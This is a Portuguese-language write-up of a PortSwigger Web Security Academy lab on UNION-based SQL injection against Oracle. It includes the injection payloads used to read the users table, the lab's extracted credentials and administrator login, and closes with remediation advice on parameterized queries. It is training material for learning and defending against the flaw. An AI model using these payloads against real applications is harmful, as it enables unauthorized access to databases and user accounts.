# SQL Injection Attack - Listing the Database Contents on Oracle

> PortSwigger Web Security Academy

## Overview

Este laboratório demonstra uma vulnerabilidade de SQL Injection baseada em `UNION`, permitindo a extração de informações diretamente do banco de dados Oracle.

O objetivo consiste em identificar a estrutura da consulta SQL executada pela aplicação, localizar a tabela que contém credenciais de usuários, extrair os dados armazenados e utilizar as credenciais do usuário administrador para obter acesso à aplicação.

---

## Lab Information

| Item       | Value                            |
| ---------- | -------------------------------- |
| Platform   | PortSwigger Web Security Academy |
| Category   | SQL Injection                    |
| Technique  | UNION-based SQL Injection        |
| Database   | Oracle                           |
| Difficulty | Practitioner                     |
| Status     | Solved                           |

---

## Objective

Extrair o conteúdo da tabela de usuários e realizar login como `administrator`.

---

## Reconnaissance

A aplicação disponibiliza um filtro de produtos através do parâmetro:

```http
/filter?category=Accessories
```

Como o parâmetro era refletido na consulta SQL do backend, ele tornou-se o principal vetor de ataque para exploração da vulnerabilidade.

---

## Step 1 - Determining the Number of Columns

O primeiro passo consistiu em identificar a quantidade de colunas retornadas pela consulta original.

Após alguns testes, foi possível determinar que a consulta retornava duas colunas.

---

## Step 2 - Identifying Text-Compatible Columns

Para verificar quais colunas aceitavam valores textuais, foi utilizada uma consulta UNION contra a tabela padrão do Oracle:

```sql
' UNION SELECT 'abc','def' FROM dual--
```

### Result

A aplicação exibiu os valores:

```text
abc
def
```

Confirmando que ambas as colunas eram compatíveis com dados do tipo string.

---

## Step 3 - Extracting User Data

Após confirmar a estrutura da consulta, foi possível consultar diretamente a tabela que armazenava usuários e senhas.

Payload utilizado:

```sql
' UNION SELECT USERNAME_EXCQHO,PASSWORD_QZJBAD FROM USERS_RPRXAB--
```

---

## Result

A aplicação retornou os seguintes registros:

| Username      | Password             |
| ------------- | -------------------- |
| administrator | ky1kozrkz611bbz0xqda |
| carlos        | l88c96uclcih2rhzlush |
| wiener        | phxxqqsvbq4i7zpce389 |

---

## Step 4 - Administrator Login

Com as credenciais obtidas, foi realizado login utilizando:

```text
Username: administrator
Password: ky1kozrkz611bbz0xqda
```

---

## Successful Authentication

Após a autenticação, a aplicação exibiu a mensagem:

```text
Congratulations, you solved the lab!
```

E a conta autenticada foi identificada como:

```text
administrator
```

---

## Technical Analysis

A vulnerabilidade ocorre porque a entrada fornecida pelo usuário é incorporada diretamente na consulta SQL executada pela aplicação.

Uma implementação vulnerável pode ser semelhante a:

```sql
SELECT product_name, description
FROM products
WHERE category = '$user_input';
```

A ausência de consultas parametrizadas permite que um atacante injete cláusulas `UNION SELECT` para recuperar dados de tabelas arbitrárias.

---

## Impact

Em um ambiente real, essa vulnerabilidade poderia permitir:

- Enumeração do banco de dados;
- Descoberta de tabelas sensíveis;
- Extração de credenciais;
- Acesso não autorizado a contas;
- Escalada de privilégios;
- Comprometimento completo da aplicação.

---

## Remediation

### Use Parameterized Queries

```sql
SELECT product_name, description
FROM products
WHERE category = ?;
```

### Additional Recommendations

- Prepared Statements
- Input Validation
- Principle of Least Privilege
- Secure Error Handling
- Database Activity Monitoring
- Security Testing During Development

---

## Skills Practiced

- UNION-based SQL Injection
- Oracle Database Enumeration
- Data Extraction
- Credential Disclosure
- Authentication Compromise
- Web Application Security

---

## Lessons Learned

Este laboratório demonstrou como uma vulnerabilidade de SQL Injection pode ser utilizada não apenas para contornar autenticação, mas também para extrair informações sensíveis diretamente do banco de dados.

A utilização da técnica `UNION SELECT` permitiu identificar tabelas, recuperar credenciais de usuários e comprometer completamente o mecanismo de autenticação da aplicação.

---

## References

- SQL Injection
- UNION Attacks
- Oracle Database
- PortSwigger Web Security Academy